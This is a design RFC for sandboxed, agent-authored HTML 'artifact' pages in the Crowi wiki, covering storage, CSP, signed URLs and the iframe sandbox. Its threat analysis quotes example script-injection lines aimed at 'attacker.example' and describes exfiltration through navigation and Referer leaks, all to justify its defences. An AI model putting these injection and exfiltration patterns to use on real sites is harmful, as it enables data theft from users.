# RFC-0020: HTML Artifact Pages

- **Status**: Draft
- **Target**: v2
- **Owner**: Sotaro

## Summary

Crowi pages currently hold Markdown only. This RFC introduces a second page kind, the *artifact*, whose body is a single self-contained HTML document rendered inside a sandboxed iframe. Artifacts are written programmatically through the existing page API — by agents over MCP, and by people or scripts over the CLI — and read in the browser. What v1 withholds is an in-browser editing surface, not a class of author.

The motivating consumer already exists. Agents write documents into Crowi over MCP and those documents are read by humans, but prose is a poor medium for things that are inherently diagrammatic — architecture topologies, state machines, data relationships, comparison matrices. Today an agent that wants to explain a graph has to describe it in sentences that the reader must reassemble mentally. Letting the agent emit a rendered diagram instead removes that reassembly step entirely.

The entire security posture rests on one idea: an artifact must never execute in a security context that can reach Crowi. Everything below is either a mechanism for enforcing that or a consequence of it.

## Goals

- Store and serve agent-authored HTML documents as first-class Crowi pages, sharing the existing path namespace, ACL, revision history, rename and delete semantics.
- Execute artifact content in an isolated context that cannot read Crowi credentials, call Crowi APIs, or otherwise reach the Crowi origin. See *Delivery: response headers* for what this does and does not cover.
- Add no new collections and no new required schema fields, so that a future relational migration is not made harder by this feature.
- Fail loudly when the deployment is not configured to host artifacts safely, rather than silently degrading to an unsafe configuration.
- Remain deployable by a self-hosting operator who controls only a single domain.

## Non-goals

**Multi-file artifacts.** An artifact is one HTML document. There are no sibling assets, no relative-path resolution, and no directory semantics. A page path identifies exactly one document, as it does for Markdown.

**React and JSX artifacts.** Supporting them would require either browser-side transpilation, which mandates `'unsafe-eval'` in the artifact CSP and removes one of the sandbox's layers, or a build pipeline inside Crowi. Neither is justified here. The ergonomic value of a component framework is almost entirely about reducing the cognitive load of human authorship and maintenance; artifacts are machine-authored and typically short-lived, so that value does not accrue, while the costs do. A framework path would additionally bind Crowi to an external provider's library set — pinned versions of charting, icon and 3D libraries, and a prebuilt utility-class stylesheet — such that upstream changes silently break stored artifacts. Agents are instructed to emit plain HTML via the MCP tool description, and ingest rejects JSX payloads. See *Reversibility* for how this decision can be revisited without disturbing the rest of the design.

**In-browser editing.** Crowi's editing surface is the collaborative editor, and artifacts are not given one: no editor, no preview-and-save loop in the browser. Writes reach an artifact the way any programmatic client reaches a page — over MCP or the CLI — so what is excluded is a surface, not an author. This is a deferral rather than a rejection, but nothing in this RFC should be designed around a hypothetical editor.

**Concurrent editing.** Artifacts are not integrated with Yjs or Hocuspocus. Writes are whole-document replacements.

**Server-side execution.** Crowi never executes artifact content, never renders it headlessly, and never generates thumbnails or previews from it. Artifact HTML is opaque text to the server, subject only to structural validation.

**Artifact-to-Crowi interaction.** An artifact cannot read the current user, query pages, or call the Crowi API. Any such capability would require punching a hole in `connect-src`, which is the single most load-bearing directive in the policy below.

## Background

### What agents actually produce

Two distinct shapes exist in agent-produced "artifact" output, and only one of them is directly usable.

A plain HTML artifact is genuinely self-contained: markup, styles and scripts are inline in one file, and it runs by being handed to a browser. Nothing more is needed.

A component-framework artifact is a single file but is *not* self-contained. It exports a component and assumes an invisible surrounding harness that supplies transpilation, the framework runtime, a stylesheet, and resolution of bare module specifiers. That harness is the host's responsibility, and adopting it means adopting the host's library inventory and version pins as an ongoing obligation.

Consequently the storage model is a single HTML string, not an `html` / `css` / `js` triple. The triple corresponds to neither artifact shape, and inventing it would mean asking agents to decompose a document they already emit in one piece, then recomposing it on read.

### Why sandboxing must be about origin, not attributes

The `sandbox` iframe attribute is necessary but not sufficient. An iframe carrying `sandbox="allow-scripts"` without `allow-same-origin` already runs in an opaque origin, so the embedded case is well defended. The exposure is the *un-embedded* case: a user, or an attacker-supplied link, navigating a browser tab directly at the artifact's URL. That request has no iframe and therefore no sandbox attribute. If the response is served from the Crowi origin with a normal HTML content type, the artifact's scripts execute with full Crowi origin privileges — a stored cross-site scripting vulnerability with agent-controlled payload.

Everything in the delivery design follows from closing that specific hole.

## Architecture

### Request flow

```
                     Crowi origin                    Artifact origin
                  (session cookies)                  (no cookies ever)
                          |                                  |
  1. GET /path/to/page    |                                  |
  ------------------------>                                  |
     ACL check, resolve revision                             |
     mint signed token                                       |
  <------------------------                                  |
     page shell + <iframe src=...>                           |
                          |                                  |
  2. GET /a/{rev}?t={token}                                  |
  --------------------------------------------------------->|
                          |          verify HMAC, exp, revision match
                          |          serve stored HTML + frame bridge
                          |          + CSP, + sandbox, no Set-Cookie
  <---------------------------------------------------------|
                          |                                  |
  3. artifact executes in opaque origin                      |
     connect-src 'none'  -> no fetch anywhere                |
     no cookies present  -> nothing to steal                 |
     no allow-same-origin -> no DOM access to parent         |
```

### Storage

Artifacts reuse `pages` and `revisions` unchanged. A discriminator field selects the interpretation of the revision body:

```
Page     { path, contentType: 'markdown' | 'artifact', ... }   // denormalized copy
Revision { body, contentType: 'markdown' | 'artifact', ... }   // authoritative
```

`Revision.contentType` is authoritative because the type is a property of the stored bytes, not of the page. A page converted from Markdown to artifact still has Markdown in its older revisions; rendering history correctly requires reading the type from the revision being rendered. `Page.contentType` is a denormalized copy of the latest revision's type, maintained on write, existing so that listing and routing avoid a join.

Path uniqueness across Markdown and artifact pages is obtained for free, since both live in `pages` under the existing unique index on path. This is the primary reason for not introducing a separate collection: MongoDB cannot express a uniqueness constraint spanning two collections, so a split would require application-level checks with an unavoidable race window.

`renderedAst` does not exist for artifacts. There is no Markdown AST to derive; the stored HTML itself is what delivery serves.

### Interaction with RFC-0009

Artifacts participate in the snapshot-plus-incremental scheme without modification. Text diffing applies to HTML as readily as to Markdown, and because artifacts carry no `renderedAst`, snapshots are inherently light — the bulk of the storage reduction RFC-0009 achieves for Markdown comes from confining `renderedAst` to snapshots, and that cost is simply absent here.

One adjustment is required. RFC-0009's safety valve triggers on large pastes, which is a human-editing signal. Artifact writes are whole-document replacements rather than incremental edits, so a substantial fraction of artifact revisions will produce a diff comparable in size to a full snapshot, at which point storing a diff is pure overhead. The valve should therefore be generalised from a paste-size heuristic to a ratio test: when `len(diff) / len(body)` exceeds a threshold, write a snapshot regardless of chain depth or elapsed time. This generalisation is strictly an improvement for Markdown too, and is proposed as an amendment to RFC-0009 rather than as artifact-specific behaviour.

### Normalisation happens at ingest

Validation and normalisation run once, on write, and the result is what gets stored. Read serves the stored bytes unchanged, followed by one fixed script, the frame bridge (see *Delivery: frame bridge*). This keeps artifacts free of derived data and keeps the served bytes auditable: everything past the stored bytes is a constant. The single configurable input to delivery is the web-font setting, and turning it off degrades a stored artifact's typography rather than breaking it, so a policy change cannot leave an existing artifact inoperable. See *No external references*.

Ingest rejects, rather than sanitising:

- any reference to another origin, with the single exception of the web-font origins when that setting is enabled
- `<script type="text/babel">`, `type="text/jsx"`, or other transpiler-dependent script types
- module specifiers of every form — bare, relative, and absolute — since no module may be loaded from outside the document
- references to relative paths, which cannot resolve since artifacts are single documents
- payloads exceeding the configured size limit

Rejection returns a structured error from the API, surfaced by whichever client made the write, so the author can correct and retry. Silent stripping is avoided deliberately: an agent that believes its chart library loaded, when it did not, produces a blank page and no diagnostic.

### Delivery: origin isolation

Two deployment modes are supported. The distinction is where artifacts are served from, and it is the operator's decision.

**Mode A — separate origin (recommended).** The operator sets `CROWI_ARTIFACT_ORIGIN` to a domain distinct from the Crowi origin. A wholly separate registrable domain is preferred over a subdomain, since a subdomain remains within reach of cookies scoped with an explicit `Domain=` attribute and shares the site for `SameSite` purposes. In this mode the artifact origin is a cookie-free zone: Crowi never issues a cookie for it, so direct navigation to an artifact URL — sandbox attribute or not — yields a document with no ambient authority and nothing to steal.

**Mode B — same origin with document-level sandboxing (permitted).** Requiring a second domain would put this feature out of reach for a large share of self-hosted deployments, which is not an acceptable outcome for a project whose primary distribution is self-hosting. Mode B therefore serves artifacts from the Crowi origin under a path prefix, and closes the direct-navigation hole by emitting `Content-Security-Policy: sandbox allow-scripts` on the artifact response. That header applies sandboxing to the document itself rather than to an embedding frame, forcing an opaque origin even when the URL is opened directly in a tab. Scripts still run; access to the Crowi origin's storage and cookies does not.

Mode B must be enabled explicitly by an administrator, and the admin UI must state its residual risk plainly. Requests are still transmitted with Crowi session cookies attached — the document cannot read them, but a reverse proxy or CDN that strips or overrides response headers removes the entire protection, and the failure is silent. Mode A has no equivalent single point of failure. Where an operator can obtain a second domain, they should.

Neither mode is the default. With no artifact origin configured and Mode B not explicitly enabled, artifact rendering is disabled: pages of type `artifact` display an explanatory notice instead of an iframe, and writes are rejected with a configuration error. There is no fallback to unsandboxed same-origin delivery under any circumstance.

### Delivery: authorisation without cookies

The artifact origin must not receive cookies, so access control cannot rely on them. Instead the Crowi origin performs the ACL check while rendering the page shell, then mints a short-lived token over the tuple `(pageId, revisionId, userId, exp)`, HMAC-signed and carried in the iframe URL.

The signing key is derived via HKDF from the application secret with an artifact-specific info string, and is not the raw JWT secret. Reusing a single secret across unrelated signing purposes was identified as a defect during RFC-0014 review; the same reasoning applies here.

Including `revisionId` in the URL makes responses immutable and cacheable, and makes the rendered content deterministic across reloads.

### Delivery: response headers

Artifact responses carry:

```
Content-Security-Policy:
  default-src 'none';
  script-src 'sha256-…' …;
  style-src  'sha256-…' … [https://fonts.googleapis.com];
  img-src    data: blob:;
  font-src   [https://fonts.gstatic.com];
  connect-src 'none';
  frame-ancestors {crowi-origin};
  form-action 'none';
  base-uri 'none';
  sandbox allow-scripts;          # Mode B only
Referrer-Policy: no-referrer
X-Content-Type-Options: nosniff
Cache-Control: private, immutable
```

The two font origins in brackets are present only when the web-font setting is enabled; with it off, `style-src` carries the hashes alone and `font-src` is absent, leaving `default-src 'none'` to cover it. They are the only values in this policy an operator can influence.

**Inline code is authorised by hash, not by nonce.** An earlier draft used a per-revision nonce: ingest generated one, injected it onto every accepted inline `<script>` and `<style>`, and recorded it in a reserved `<meta>` so delivery could emit `script-src 'nonce-…'` without reparsing the body. That design is unsound, and the flaw is fatal rather than incidental. A nonce authorises *an element that carries it*, whatever that element loads; and the nonce has to be readable, because it sits in the served bytes. An accepted inline script can therefore read it and append `<script nonce="…" src="https://attacker.example/x.js">`, which the policy then authorises. Every external reference this design rejects at ingest becomes reachable at runtime, which empties the self-contained guarantee of its meaning.

A hash has no such property. `'sha256-…'` matches one exact body of inline code and nothing else, so an attacker-authored element — external or inline — matches no hash and does not run. Ingest computes the digest of each accepted inline block and records it in a reserved `<meta>`; delivery reads those markers and emits the hashes, still serving the stored bytes unchanged. No attribute is injected onto the blocks themselves. The one hash delivery adds on its own is the frame bridge's (see *Delivery: frame bridge*), which leads `script-src` whether or not the document has scripts of its own.

One residual remains, and it is accepted rather than closed. CSP Level 3 lets a hash-source in `script-src` also match an *external* `<script>` whose `integrity` attribute carries the same hash, and the policy must not rely on browsers declining to implement that. An accepted inline script can therefore append `<script src="https://attacker.example/x.js" integrity="sha256-<its own digest>">` at runtime, and the browser issues that request even under `connect-src 'none'`. Subresource integrity then refuses to run anything but the identical bytes, so no new code executes; what escapes is the request itself, with whatever the script encoded into the URL and the viewer's IP and user agent. No directive closes this path: a nonce is readable by the script that carries it and is strictly weaker, and Trusted Types would break most existing libraries. It is accepted because it takes a deliberately hostile author, exposes only what the artifact itself already knows, cannot reach the Crowi session or API, and is no worse than what an ordinary Markdown page can already do with an external image.

**The digests are recorded per kind, in two markers.** Ingest appends both to the end of `head`:

```html
<meta name="crowi-artifact-script-digests-v1" content="sha256-… sha256-…">
<meta name="crowi-artifact-style-digests-v1"  content="sha256-…">
```

Each `content` holds the base64 SHA-256 of every accepted inline block of that kind, in tree order, space-separated, covering both the HTML and the SVG namespace. A kind with no accepted blocks still gets its marker, with an empty `content`, so delivery never has to branch on a marker's absence.

Splitting by kind is what makes the policy above emittable. `script-src` and `style-src` are separate directives, so delivery needs to know which hash belongs to which. A single mixed list would leave two options, and both are unacceptable: putting every hash in both directives lets a style digest authorise a script, which gives back exactly the property the move away from nonces was meant to remove; re-parsing the body at delivery time discards the reason for recording the digests at ingest at all. Two markers let delivery pass each `content` straight into its matching directive, with no parsing beyond splitting on spaces.

The `v1` suffix names the format, not the artifact. These markers are part of the stored bytes, so a later format needs a new name and a re-ingest of anything already stored under the old one.

The change also removes a defect in the authoring loop. With a nonce, the served bytes carried a value the author was forbidden to send back, so the ordinary fetch–edit–save cycle over MCP or the CLI failed on every attempt. Hashes are derived from content, so ingest simply discards any reserved marker on input and recomputes it: a forged marker is not a threat to be rejected, it is a value about to be overwritten.

`connect-src 'none'` is the directive that matters most. With it in place, an artifact cannot call the Crowi API and cannot open a scripted connection to a third-party endpoint.

It does not, on its own, make an artifact incapable of exfiltration, and an earlier draft of this section overstated what it buys. Two channels survive it. A frame may navigate *itself* — `connect-src` does not govern navigation, `navigate-to` was dropped from CSP3 and never shipped, and no `sandbox` flag restricts a frame's navigation of its own browsing context; `allow-top-navigation` withholds only the *containing* tab. And a request leaving the frame carries a `Referer` naming the artifact URL, which contains the signed token — a capability, not merely a location.

A third channel existed while this design carried a CDN allowlist: a subresource fetched from an allowlisted origin carries whatever the artifact puts in its query string, making that origin's operator a recipient. *No external references* removes it by removing the allowlist.

Both are closed: the second by `Referrer-Policy: no-referrer` above, the first by the shell policy below.

**The page shell restricts where its frame may go.** Sandboxing the artifact document does not constrain the artifact's own navigation, but the *embedding* document's `frame-src` does: a nested browsing context is checked against its parent's policy on every navigation, including ones the frame initiates for itself and any redirect that follows. The Crowi page shell therefore serves `Content-Security-Policy: frame-src {artifact-origin}`. A policy naming only `frame-src` enforces only `frame-src`, so this composes with the application's existing response headers without disturbing script or style handling. Without it, an artifact closes the loop with a single assignment to `location.href`.

That defence has one boundary worth stating rather than discovering. It exists only where there is a parent: a browser tab pointed directly at an artifact URL has no embedding document and therefore no `frame-src`. Mode A and Mode B already ensure such a tab holds no Crowi authority, so what remains at risk there is what the user types into that tab. The same boundary governs ordinary links: an `<a href>` to a third-party site is inert in the embedded case, where `frame-src` applies, and is an ordinary working link in a directly-opened tab, where nothing constrains it. Author-facing documentation should describe link behaviour as a property of the embedded case rather than of artifacts as such. **The guarantee this design makes is that an artifact cannot reach Crowi — its origin, its credentials, or its API. It is not a guarantee that an artifact cannot transmit what a user types into it, and the sandboxed-content indicator should not be read as promising one.**

`frame-ancestors` restricted to the Crowi origin prevents third-party sites from embedding artifacts and presenting them as their own.

### The page surface

An artifact page keeps the chrome of a Markdown page and replaces only the part that renders the body. Title, breadcrumb, author and timestamps, comments, likes, watch, share and history all behave as they do for Markdown, because none of them read the body. Treating that as the default — rather than designing a separate artifact page shell — is the decision here: an artifact is a page whose body renders differently, not a different kind of object.

**Width.** Markdown pages reserve a right rail for the table of contents and cap the body at a readable measure. Neither applies to an artifact. There is no heading structure to extract, so the rail has nothing to hold; and the width cap exists to keep prose lines readable, which is a property of prose rather than of a rendering surface. **Both go together.** Removing the rail alone would leave the artifact at the same capped width with empty space beside it, which is the worst of the two layouts. An artifact page's column therefore spans the body column and the rail together, and it is the whole column that widens — title, page actions, body, and the comments and backlinks under it — since a wide body under a prose-width header and prose-width comments reads as two layouts on one page. It does not bleed to the viewport edge: the left edge stays where a Markdown page's is, and the application header widens to the same right edge.

**Maximizing.** A wide artifact can be maximized to fill the viewport, and from there put into the browser's full screen where the browser allows it for an arbitrary element (not iPhone Safari). The frame is restyled in place rather than moved into a dialog: moving an iframe reloads it, which would discard what the reader did inside the artifact and, once the one-minute signed URL has expired, fail to load at all. Escape restores it, including while focus is inside the artifact (see *Delivery: frame bridge*). The sandboxed-content indicator stays visible in the maximized view. The artifact itself is never granted full screen; only the shell's own control requests it.

**Menu.** The page menu divides three ways rather than two.

- *Format-specific, hidden.* Copy markdown names a format the page does not have, and a whole HTML document on the clipboard has no destination a reader would paste it into.
- *Format-specific, substituted.* Download markdown becomes download HTML. The objection to the copy action does not apply here: the download names the format the page actually holds, and it is the reader's way to keep or inspect an artifact outside Crowi. **It must be served as an attachment.** Serving the stored HTML inline from the Crowi origin would render it in a context that can reach Crowi, which is the exact hole Mode A and Mode B exist to close — a download route that omits `Content-Disposition: attachment` reopens it while looking like a convenience feature.
- *Generic, kept.* History, rename, delete, like, watch, share, comments. These operate on the page, not the body.
- *Undefined, hidden.* Portalize. A portal is a page whose Markdown body introduces an index of its children; what an artifact body means in that position has never been defined. It is hidden because the semantics are absent, not because they were considered and rejected — if a use emerges, define the behaviour first and then surface the action.

**Kind.** Above the title sits the pill a portal carries in its header — here the `layout-freeform` glyph and the word *artifact*. The list-row rule below (an icon for a kind, a pill for a state) does not carry over: a header has no state pills beside it to be mistaken for, and the portal header already uses this pill to say what kind of page it is.

**Title.** An artifact must have a title, as any page must. This is not a new artifact-specific rule and needs no new enforcement: it is the existing page requirement, and ingest adds nothing on top of it.

### Marking artifacts in page lists

A reader scanning a list should be able to tell an artifact from a Markdown page before opening it.

The list row already has a vocabulary for this, and it distinguishes two things. **An icon states what a page is** — a compass for a portal, a link for link-only sharing, a lock for a private page — while **a coloured pill states what state a page is in**, as draft and deleted do. Being an artifact is a kind, not a state: it is intrinsic, permanent, and not a stage the page passes through. **It therefore takes an icon, in the same muted treatment as its neighbours.** A pill would place artifacts in the draft-and-deleted bucket and imply the page is in some temporary condition. The sidebar tree follows the same rule: an artifact page's row carries the icon after its label, where a portal's carries the compass.

The glyph is `layout-freeform`. What separates an artifact from a Markdown page, for someone about to click it, is that it composes its own layout: a Markdown page is always the same single column, and an artifact is whatever it arranges itself to be. That is the quality the icon should carry.

Glyphs shaped like documents — a book, a scroll — were passed over because every page is a document, so they distinguish nothing. Glyphs describing the mechanism, such as circuitry for "scripts run here", do distinguish, but on a wiki they can be read as describing the page's *subject* rather than its kind; the neighbouring compass, link and lock have no such ambiguity, because each of them names what the page is rather than how it works.

### Delivery: embedding

The page shell embeds the artifact with `sandbox="allow-scripts"` and nothing else. Three omissions are deliberate:

`allow-same-origin` is omitted because combining it with `allow-scripts` permits a same-origin document to remove its own sandboxing, which would defeat the mechanism in Mode B entirely.

`allow-top-navigation` is omitted so that an artifact cannot redirect the containing tab, which would otherwise make artifacts a convenient phishing vector inside a trusted wiki.

`allow-forms` and `allow-popups` are omitted for the same reason.

The practical cost is that `localStorage` and `sessionStorage` are unavailable inside artifacts. This is not a meaningful loss for the target use case, and agent-authored artifacts are already conventionally written without browser storage.

### Delivery: frame bridge

The frame is sized to the artifact's content, so the page scrolls as one document instead of carrying a second scrollbar inside the frame. Only the artifact can measure that height: it runs on an opaque origin, so the page cannot read its layout.

Delivery therefore appends one fixed script, the frame bridge, after the stored document. It observes the document's size and posts `{ type: 'crowi:artifact-height', height }` to the page shell, which sits two frames up. Because the script is a constant, so is its digest, and delivery puts that digest first in `script-src` for every artifact, including one with no scripts of its own. The stored bytes are not touched: the download route serves exactly what was stored, and the fetch–edit–save loop never sees the script.

The page shell accepts a report only from the artifact's window, recognised by identity because its origin is opaque, and only as a finite positive number, capped so that an artifact cannot stretch the page without bound. The artifact's own code can post the same message, which grants it nothing it could not already do by making its content taller. Until a report arrives, the frame keeps a fixed viewport-relative height and the artifact scrolls inside it.

A document sized from the viewport, such as a body with `min-height: 100vh` plus padding, overflows by the same amount at every frame height, so following it would grow the frame forever. The script withholds a report when the viewport has grown since its last one and the overflow is unchanged, and that remainder scrolls inside the frame.

The same script forwards Escape. Key events inside the cross-origin frame never reach the page shell's listeners, so without it a maximized frame could not be restored from the keyboard while focus is inside it. The script posts `{ type: 'crowi:artifact-escape' }` for an Escape the artifact did not cancel, checked after the artifact's own listeners have run, so an artifact that uses Escape for itself keeps it. The page shell accepts the message under the same window-identity check as a height report and ignores it in full screen, where Escape belongs to the browser.

### No external references

**An artifact may not reference anything outside itself.** No scripts, stylesheets, images or modules from another origin; no relative paths, which cannot resolve for a single document anyway. Markup, styles and behaviour are inline, and binary assets are embedded as `data:` URIs.

An earlier draft carried a curated CDN allowlist, on the reasoning that charting and visualisation libraries would otherwise be unreachable and the feature would lose most of its value. That reasoning does not survive contact with how these documents are actually authored. An agent cannot inline a library it does not possess, and it has no fetch step at authoring time, so "load d3 from a CDN" and "inline d3" were never two available options — the realistic authoring mode is hand-written markup, CSS, SVG and vanilla JavaScript, with or without an allowlist. The allowlist bought little and cost a great deal: a mutable policy whose narrowing breaks stored artifacts, an admin surface to maintain it, a static-analysis obligation that cannot be discharged completely (a stylesheet's own `url()` references, a URL assembled at runtime, and the transitive imports of a permitted module are all beyond what ingest can enumerate), and — most importantly — a third party receiving whatever an artifact chooses to put in a request to it.

Removing it collapses all four. `default-src 'none'` with no exceptions means no request leaves the frame, which closes the CDN-operator exfiltration channel described above outright rather than bounding it.

**One exception: web fonts, off by default.** Typography is the one part of a document's appearance an agent cannot produce for itself — layout, colour and diagrams it can draw, but a typeface has to come from somewhere. A single boolean setting permits `fonts.googleapis.com` and `fonts.gstatic.com`, whose origins are fixed in code rather than configured; there is no list to edit, only a checkbox.

Two properties make this exception safe where a general allowlist was not. **A blocked font degrades a document; a blocked script breaks it.** Turning the setting off therefore does not break stored artifacts — they fall back to a system font stack — so the mutable-policy problem that condemned the allowlist does not arise here. And a font is a passive asset: it is rendered, not executed.

What remains is a disclosure rather than a vulnerability: Google observes the viewer's IP address and whatever the request carries. An artifact's author chooses the requested family name, so a low-bandwidth channel exists in principle, but its recipient is Google rather than the artifact's author. **The setting defaults to off** because Crowi is deployed inside organisations that deliberately close their network, and an artifact view silently reaching a third party is not a decision to make on an operator's behalf. When it is off, ingest rejects a font reference rather than letting it fail quietly at view time.

### Execution starts when the page is opened

Opening an artifact page mints its signed delivery URL and renders the sandboxed frame immediately, once delivery is confirmed enabled — there is no separate confirmation step between opening the page and running its content. An earlier draft withheld the frame behind an explicit "Run" action, reasoning that this bounded a runaway artifact's damage to a deliberately opened tab; that reasoning does not survive the fact that opening the page tab is itself already the deliberate act guarding this, and a second click in front of every single view added friction without a second decision behind it. Listing or linking an artifact still never executes it — only the page's own body mounts the frame, so a list row, a search result, or a backlink stays inert. There is no separate stop control: leaving the page, or switching to another revision, unmounts the frame together with everything it allocated.

The shell displays a persistent indicator that the frame contains sandboxed, agent-authored content, so that a user cannot mistake artifact-rendered chrome for Crowi's own interface. The sandbox and CSP from *Delivery: embedding* bound what a runaway or hostile artifact can do regardless of how its frame came to exist.

### Embedded artifacts

A Markdown page can run an artifact inside its text: an HTML attachment of the page, linked on a paragraph of its own with the `#crowi-artifact` fragment, is shown as a sandboxed frame at that position.

- An embedded artifact is part of a Markdown page's body, which is edited in the Web editor and in collaborative sessions as usual. What is edited is the link line; the HTML itself is an immutable attachment, so the rule that an artifact page's body is written only through the CLI or MCP does not apply.
- One page can run several frames. A frame starts when it comes near the viewport; frames off screen, and the page's appearances in lists, search results and backlinks, stay inert.
- The safety premises do not change: delivery from the artifact origin, `sandbox="allow-scripts"` only, hashes of inline scripts and styles recorded at ingest and emitted in the CSP, no external references, `connect-src 'none'`, and the visible sandbox indicator. Ingest runs once, at upload, and the delivery token is signed with a key separate from the one for artifact pages.

## Resolved decisions

**A single HTML string, not an html/css/js triple.** The triple matches neither shape of real agent output and would require decomposition on write and recomposition on read.

**No new collections and no new required fields.** A discriminator on `Revision`, denormalised to `Page`, is the entire schema change. Path uniqueness, ACL, rename, delete and history all continue to work without modification. A relational migration remains a `pages` → `revisions` foreign key; nullable-column sprawl and key-less embedded documents, which are the actual sources of pain in such a migration, are avoided.

**`Revision.contentType` is authoritative.** Type is a property of the stored bytes. Deriving it from `Page` alone would render historical revisions with the wrong renderer after a type conversion.

**Ingest-time normalisation, unchanged read.** Keeps artifacts free of derived data and keeps served bytes auditable: the stored bytes go out as stored, followed only by the constant frame bridge.

**Reject rather than sanitise.** Silent stripping produces silent breakage that the authoring agent cannot diagnose.

**`connect-src 'none'` is non-negotiable.** No artifact-side feature justifying its relaxation has been identified.

**Mode A recommended, Mode B permitted, neither default.** Absent explicit configuration, artifacts do not render. Unsandboxed same-origin delivery is never reachable by configuration.

**A write is refused before the deployment can serve it.** "Artifacts do not render" is not sufficient on its own: a deployment with no delivery mode configured would otherwise accumulate stored, executable documents it has no safe way to show, and the operator would discover the problem only when someone opened one. The check that decides whether artifact writes are permitted is therefore a small shared policy — a single fail-closed answer to "is artifact delivery configured" — that ingest consults before storing anything. It is introduced with the ingest work rather than with delivery, because that is where the first durable artifact would otherwise be created.

**Signing key derived via HKDF, not the raw application secret.** Consistent with the finding in RFC-0014 review.

**No React or JSX.** See Non-goals.

**No external references, and therefore no CDN allowlist.** An agent cannot inline a library it does not have, so an allowlist never made large libraries reachable in practice; what it did add was a mutable policy, an admin surface, an undischargeable static-analysis obligation, and a third-party recipient. Web fonts are the one exception, behind a boolean that defaults to off. The requirement is stated in the MCP tool description and the CLI's help text.

**Artifacts are indexed by path and title only.** Indexing raw markup would pollute results with tag noise, and extracting text implies parsing and therefore derived data. Restricting indexing to fields every search driver already handles keeps Mongo and external backends behaviourally identical.

**No in-place conversion between Markdown and artifact.** Create selects the kind; update preserves it. The revision model handles conversion correctly, but the operation has no demonstrated use, and permitting it would put mixed-kind history in front of every reader of a page's timeline.

**A distinct size limit, not the Markdown one.** The two bodies have unrelated size distributions. The starting values are a 2 MiB default with a 10 MiB configurable maximum, measured over the normalised UTF-8 bytes.

**A disabled deployment shows a notice and an attachment-only download.** Not a raw source view: rendering stored HTML as text in the page is a rendering decision that invites the same mistakes the delivery design exists to prevent, and the download route already has to exist for the page menu.

## Reversibility

The React exclusion is deliberately structured to be reversible without touching the delivery, storage or CSP design. Should a case for it emerge, the sound path is to transpile and bundle at ingest, on the server, and store the resulting single HTML document. The stored artifact would then be indistinguishable from a hand-emitted one; delivery, CSP, sandboxing and RFC-0009 integration would all be unaffected. Build cost is incurred once per write rather than once per view, and build failure surfaces as a fail-fast ingest rejection with a diagnostic the authoring agent can act on. Nothing in this RFC should be designed in a way that forecloses that option, and equally nothing should be built in anticipation of it.

## Open questions

None outstanding. The six questions this RFC carried in draft — allowlist contents, import maps, size limit, search indexing, type conversion, and the disabled-deployment surface — are recorded under *Resolved decisions*. The first two were dissolved rather than answered: with no external references there is no allowlist to populate and no specifier to resolve.

## Implementation plan

**Phase 1 — Storage.** Add the type discriminator to `Revision` and `Page`, maintain the denormalised copy on write, and route rendering by revision type so that historical revisions display correctly. No delivery path yet.

**Phase 2 — Ingest.** Validation and normalisation, the web-font setting, structured rejection errors, and the MCP tool with a description that specifies the expected output shape, with that same shape documented on the CLI's write path. At the end of this phase artifacts can be stored and their source inspected, but not executed.

**Phase 3 — Delivery.** The artifact serving route, signed-URL minting and verification, response headers, and Mode A / Mode B configuration with the startup check that disables the feature when neither is configured.

**Phase 4 — Shell.** The page-level rendering surface: placeholder, automatic execution on open, sandboxed indicator, revision navigation. Also the surrounding chrome — the widened layout that drops the table-of-contents rail and the body width cap together, the menu with format-specific and undefined actions hidden, the HTML download served as an attachment, and the artifact icon in page lists.

**Phase 5 — RFC-0009 amendment.** Generalise the snapshot safety valve from a paste-size heuristic to a diff-to-body ratio test. Separable from the phases above and beneficial to Markdown independently.

Phase 5 is sequenced after the others rather than alongside them, because the compaction behaviour it amends is not yet implemented; a specification written against absent code would describe a baseline that does not exist.
